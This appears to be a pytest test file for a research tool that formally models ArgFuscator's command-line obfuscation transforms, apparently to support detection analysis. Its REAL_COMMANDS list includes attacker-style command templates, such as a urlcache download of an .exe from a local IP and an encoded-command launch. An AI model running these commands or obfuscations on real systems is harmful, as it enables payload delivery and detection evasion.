"""The global (whole-language) ArgFuscator relation agrees with the per-command semantics.

Research extension. ``tests/test_argfuscator.py`` establishes the per-command closure against an
enumerative transliteration of the generator; here the symbolic tokeniser, the typing filter,
the dispatching modifier stages and the eraser are checked against that per-command closure.
"""
import random

import pytest

from ruleproof import argfuscator as af, argfuscator_global as ag, sfa

MARKS = "".join(ag.OPEN.values()) + ag.CLOSE_SP + ag.CLOSE_NONE + ag.CLOSE_LAST

MODS = [
    ("CharacterInsertion", {"AppliesTo": ["argument"], "Characters": ["\u00ad"], "Offset": "1", "Probability": "0.5"}),
    ("OptionCharSubstitution", {"AppliesTo": ["argument", "value"], "OutputOptionChars": ["-", "/", "\u2010"], "Probability": "0.5"}),
    ("QuoteInsertion", {"AppliesTo": ["argument", "value", "path", "url"], "Probability": "0.5"}),
    ("RandomCase", {"AppliesTo": ["command", "argument", "path", "value"], "Probability": "0.5"}),
]
ARGS = [af.Arg(("-a",), 0), af.Arg(("-b",), 1), af.Arg(("-:",), 0)]
ALPHA = ["a", "B", "-", "/", ":", "=", '"', "'", " ", " ", "\\", "x", "1", ".", "\t", "\u00a0", "\ufeff"]


def true_marking(c, args, dis_ok=True):
    """The marking of c's true tokenisation; without ``dis_ok`` the relation does not separate
    'disabled' from 'value' (no modelled modifier applies to 'disabled'), so a 'disabled' token
    is marked as a 'value'."""
    toks = af.tokenize(c, args)
    out = []
    for i, t in enumerate(toks):
        if i:
            out.append(ag.CLOSE_NONE if toks[i - 1].content[-1] in af.VALUE_CHARS else ag.CLOSE_SP)
        ty = t.type if (t.type != "disabled" or dis_ok) else "value"
        out.append(ag.OPEN[ty] + t.content)
    return "".join(out) + ag.CLOSE_LAST


def base_type(toks, i, guessed):
    """af's type of token i before the path/url/registry overrides, given the (guessed) types of
    the earlier tokens -- the global relation evaluates the WMIC context on its own guesses."""
    prev, x = toks[i - 1], toks[i]
    t = af._STRIP.sub(r"\2", x.content)
    pvc = prev.content[-1] in af.VALUE_CHARS
    if pvc or not t.startswith(tuple(af.COMMON_OPTION_CHARS)):
        if (af._WMIC.search(toks[0].content)
                and "disabled" not in guessed[1:i]
                and not (guessed[i - 1] == "argument" and pvc)):
            return "disabled"
        return "value"
    return "argument"


def commands(seed, n):
    rnd = random.Random(seed)
    out = []
    for _ in range(n):
        body = "".join(rnd.choice(ALPHA) for _ in range(rnd.randint(1, 9)))
        out.append(rnd.choice(["t ", "wmic ", " T.exe ", ""]) + body)
    return out


@pytest.fixture(scope="module")
def model():
    p = af.ToolProfile("t", 0, MODS, ARGS)
    return p, ag.GlobalModel(p)


@pytest.mark.parametrize("seed", range(12))
def test_tokeniser_and_typing_filter(model, seed):
    """Tok o TypeOK yields exactly the true marking with each token's type replaced by its true
    type or an override type (path, url, disabled); nothing else."""
    p, G = model
    for c in commands(seed, 25):
        toks = af.tokenize(c, p.args)
        M = G.marked(sfa.literal(c))
        try:
            p.check_domain(c, toks)
            in_domain = bool(toks)
        except af.OutOfDomain:
            in_domain = False
        assert (sfa.search([M])[0] == "SAT") == in_domain, (c, in_domain)
        if not in_domain:
            continue
        # expected: token 0 is 'command'; any other token carries one of the admissible types,
        # which must include its true type (soundness of the over-approximated typing)
        dis_ok = any("disabled" in applies for _, applies, _ in p.transducers())
        variants = [("", [])]                     # (marked prefix, guessed types so far)
        for i, t in enumerate(toks):
            pvc = i > 0 and toks[i - 1].content[-1] in af.VALUE_CHARS
            pre = "" if i == 0 else (ag.CLOSE_NONE if pvc else ag.CLOSE_SP)
            types = {"command"} if i == 0 else set(ag.admissible_types(pvc, t.content[0], dis_ok))
            if i:
                true = t.type if (t.type != "disabled" or dis_ok) else "value"
                assert true in types, (c, i, t.type, types)
                assert base_type(toks, i, [x.type for x in toks]) in types | {"disabled"}
            variants = [(v + pre + ag.OPEN[k] + t.content, gs + [k]) for v, gs in variants for k in sorted(types)]
        variants = [v for v, _ in variants]
        admissible = {v + ag.CLOSE_LAST for v in variants}
        got_ok = M.accepts(true_marking(c, p.args, dis_ok))
        assert got_ok, c
        for w in sfa.enumerate_strings(M, limit=400, max_len=200):
            assert "".join(ch for ch in w if ch not in MARKS) == "".join(t.content for t in toks)
            assert w in admissible, (c, w)


@pytest.mark.parametrize("seed", range(12))
def test_image_contains_exact_closure(model, seed):
    p, G = model
    for c in commands(100 + seed, 15):
        try:
            clo = p.closure(c)
        except af.OutOfDomain:
            continue
        if not af.tokenize(c, p.args):
            continue
        img = G.image(sfa.literal(c))
        ok, w = sfa.subset(clo, sfa.union(img, sfa.literal(c)))
        assert ok is True, (c, w)


@pytest.mark.parametrize("seed", range(12))
def test_stages_exact_on_the_true_marking(model, seed):
    """Dispatch + erase applied to the true marking alone is exactly the per-command closure."""
    p, G = model
    for c in commands(200 + seed, 15):
        try:
            clo = p.closure(c)
        except af.OutOfDomain:
            continue
        if not af.tokenize(c, p.args):
            continue
        L = sfa.literal(true_marking(c, p.args))
        for _, D in G.stages:
            L = sfa.image(L, D)
        L = sfa.image(L, G.erase)
        assert sfa.subset(sfa.union(L, sfa.literal(c)), clo)[0] is True, c
        assert sfa.subset(clo, sfa.union(L, sfa.literal(c)))[0] is True, c


def test_preimage_recovers_an_original(model):
    p, G = model
    L = sfa.contains(sfa.literal("-a"))
    langs = G.chain(sfa.intersect(L, sfa.concat(sfa.literal("t "), sfa.any_string(ag.BMP))))
    x = sfa.search([langs[-1]], [L])[1]           # an output that no longer contains "-a"
    assert x is not None
    c = G.preimage(L, langs, x)
    assert c is not None and "-a" in c


def test_strip_transducer_matches_javascript_replace():
    """strip_sft is functional and reproduces replace(/(['"])(.*?)\\1/g, '$2')."""
    import re
    T = ag.strip_sft()
    rnd = random.Random(7)
    for _ in range(400):
        s = "".join(rnd.choice("ab\"'\n x") for _ in range(rnd.randint(0, 9)))
        expect = re.sub(r"(['\"])([^\n\r\u2028\u2029]*?)\1", r"\2", s)
        outs = sfa.enumerate_strings(sfa.image(sfa.literal(s), T), limit=10)
        assert outs == [expect], (s, outs, expect)


def test_exact_type_languages_match_typing():
    """The exact typing languages (pulled back through quote stripping) agree with af's typing
    of the token (non-WMIC contexts)."""
    rnd = random.Random(3)
    pool = ["c:\\a\\b.txt", "http://x", "1.2.3.4", "HKLM\\x", "hkcu", "-", "/tmp", "~/x", "/a/b",
            "x.exe", "\"-x\"", "'/y'", "a", "-q", "/q", "\"a\"b", "''-x", "\\\\s\\h", ".\\x"]
    for _ in range(200):
        tok = rnd.choice(pool) + rnd.choice(["", "x", ".dll", "\""])
        for prev in ("t", "t:"):
            toks = af.tokenize(prev + (" " if not prev.endswith(":") else "") + tok, [])
            if len(toks) != 2 or toks[1].content != tok:
                continue
            k = toks[1].type
            L = ag.content_language(k, prev.endswith(":"), False, False, "command")
            assert L.accepts(tok), (prev, tok, k)
            for k2 in ag.TYPES[1:]:
                if k2 != k:
                    assert not ag.content_language(k2, prev.endswith(":"), False, False,
                                                   "command").accepts(tok), (prev, tok, k, k2)


SED_MODS = MODS + [
    ("Sed", {"AppliesTo": ["argument", "value"], "Probability": "0.5",
             "SedStatements": "s/a/ᵃ/i\ns/b/ᵇ|\U0001d41b/i\ns/\\//／/\ns/-a/-xyz/i"}),
]


@pytest.fixture(scope="module")
def sed_model():
    p = af.ToolProfile("t", 0, SED_MODS, ARGS)
    return p, ag.GlobalModel(p)


@pytest.mark.parametrize("seed", range(8))
def test_image_contains_exact_closure_with_sed(sed_model, seed):
    """With Sed (one-character, astral and multi-character statements) the whole-language
    relation still contains every per-command output."""
    p, G = sed_model
    for c in commands(300 + seed, 12):
        try:
            clo = p.closure(c)
        except af.OutOfDomain:
            continue
        if not af.tokenize(c, p.args):
            continue
        img = G.image(sfa.literal(c))
        ok, w = sfa.subset(clo, sfa.union(img, sfa.literal(c)))
        assert ok is True, (c, w)


def test_sed_outputs_survive_erasure(sed_model):
    p, G = sed_model
    img = G.image(sfa.literal("t -a b"))
    for x in ("t -ᵃ b", "t -xyz b", "t -a \U0001d41b", "t -ᵃ ᵇ"):
        assert img.accepts(x), x


FPT_MODS = SED_MODS[:1] + [("FilePathTransformer", {"AppliesTo": ["path", "value"], "Probability": "0.5",
                                                    "PathTraversal": True, "SubstituteSlashes": True,
                                                    "ExtraSlashes": True})] + SED_MODS[1:]


@pytest.mark.parametrize("mods", [MODS, SED_MODS, FPT_MODS], ids=["regular", "sed", "paths"])
@pytest.mark.parametrize("seed", range(6))
def test_local_relation_contains_exact_closure(mods, seed):
    """tau(c) <= LocalModel.image({c}) for in-domain commands (the local relation is a sound
    over-approximation of the generator)."""
    p = af.ToolProfile("t", 0, mods, ARGS)
    loc = ag.LocalModel(p)
    cs = commands(400 + seed, 12) + ["t -a c:\\x\\y.txt", "t \\\\s\\h /b:x", "t  -b  x "]
    for c in cs:
        try:
            clo = p.closure(c)
        except af.OutOfDomain:
            continue
        img = loc.image(sfa.literal(c))
        ok, w = sfa.included(clo, img)
        assert ok is True, (c, w)


REAL_COMMANDS = ["{t} -urlcache -split -f http://10.0.0.1/a.exe C:\\Users\\Public\\a.exe",
                 "{t} /i \\\\srv\\share\\x.msi /quiet", "{t} -encodedcommand ZQBjAGgAbwA=",
                 "{t} add HKLM\\Software\\X /v Y /d c:\\windows\\temp\\z.dll /f",
                 "{t} /c copy c:\\a\\b.txt d:\\c"]


def test_local_relation_on_real_profiles():
    import os
    models = os.environ.get("ARGFUSCATOR_MODELS")
    if not models or not os.path.isdir(models):
        pytest.skip("ArgFuscator models not available (set ARGFUSCATOR_MODELS)")
    n = 0
    for tool, profiles in sorted(af.load_models(models).items()):
        for p in profiles:
            loc = ag.LocalModel(p)
            for c in REAL_COMMANDS:
                c = c.format(t=tool)
                try:
                    clo, exact = p.closure_sound(c)
                except af.OutOfDomain:
                    continue
                try:          # bounded, as in the analyses (which fall back to the exact
                    img = loc.image(sfa.literal(c), max_states=60_000)   # relation)
                except MemoryError:
                    continue
                if exact:
                    ok, w = sfa.included(clo, img)
                    assert ok is True, (tool, p.index, c, w)
                else:
                    # exact closure too large: generator outputs sampled from the superset,
                    # each confirmed by exact membership
                    rnd = random.Random(n)
                    for _ in range(20):
                        w = sfa.random_word(clo, rnd, max_len=3 * len(c) + 40)
                        if w is not None and p.generates(c, w):
                            assert img.accepts(w), (tool, p.index, c, w)
                n += 1
    assert n > 100


# The modifiers added last (Regex, ReorderArgs, Shorthands, UrlTransformer) on top of Sed.
LATE_MODS = SED_MODS + [
    ("Regex", {"AppliesTo": ["argument", "value"], "Probability": "0.5", "RegexMatch": "(\\w)\\w+",
               "RegexReplace": "$1", "CaseSensitive": False}),
    ("ReorderArgs", {"AppliesTo": ["argument"], "Probability": "0.5", "SwapLongShortForm": True}),
    ("Shorthands", {"AppliesTo": ["argument", "value"], "Probability": "0.5", "CaseSensitive": False}),
    ("UrlTransformer", {"AppliesTo": ["url", "value"], "Probability": "0.5", "PathTraversal": True,
                        "LeaveOutDoubleSlashes": True, "SubstituteSlashes": True, "IpToHex": False}),
]
LATE_ARGS = [af.Arg(("-a", "-alpha"), 0), af.Arg(("-b",), 1), af.Arg(("-bravo",), 0), af.Arg(("-:",), 0)]


@pytest.fixture(scope="module")
def late_model():
    p = af.ToolProfile("t", 0, LATE_MODS, LATE_ARGS)
    return p, ag.GlobalModel(p)


@pytest.mark.parametrize("seed", range(8))
def test_image_contains_exact_closure_with_late_modifiers(late_model, seed):
    p, G = late_model
    # glued tokens (a value character, then the next token without a space) exercise the
    # token-boundary restriction of the late local stages
    cs = commands(500 + seed, 10) + ["t -alpha http://x/y", "t -bravo b", "t -a://1.2.3.4/z",
                                     "t -b:-alpha x", "t -b=bravo -a", 't -b:"-a" -bravo:',
                                     "t x:-alpha=-b: http://h/"]
    for c in cs:
        try:
            clo = p.closure(c)
        except af.OutOfDomain:
            continue
        if not af.tokenize(c, p.args):
            continue
        img = G.image(sfa.literal(c))
        ok, w = sfa.subset(clo, sfa.union(img, sfa.literal(c)))
        assert ok is True, (c, w)
        # reduced first: an inclusion in the raw local image (tens of thousands of NFA states)
        # can need gigabytes
        loc = sfa.reduce(ag.LocalModel(p).image(sfa.literal(c)), rounds=1)
        ok, w = sfa.included(clo, loc)
        assert ok is True, ("local", c, w)


def test_late_modifiers_exact_on_the_true_marking(late_model):
    p, G = late_model
    for c in commands(600, 15) + ["t -alpha http://x/y", "t -bravo b"]:
        try:
            clo = p.closure(c)
        except af.OutOfDomain:
            continue
        if not af.tokenize(c, p.args):
            continue
        L = sfa.literal(true_marking(c, p.args))
        for _, D in G.stages:
            L = sfa.image(L, D)
        L = sfa.image(L, G.erase)
        assert sfa.subset(sfa.union(L, sfa.literal(c)), clo)[0] is True, c
        assert sfa.subset(clo, sfa.union(L, sfa.literal(c)))[0] is True, c
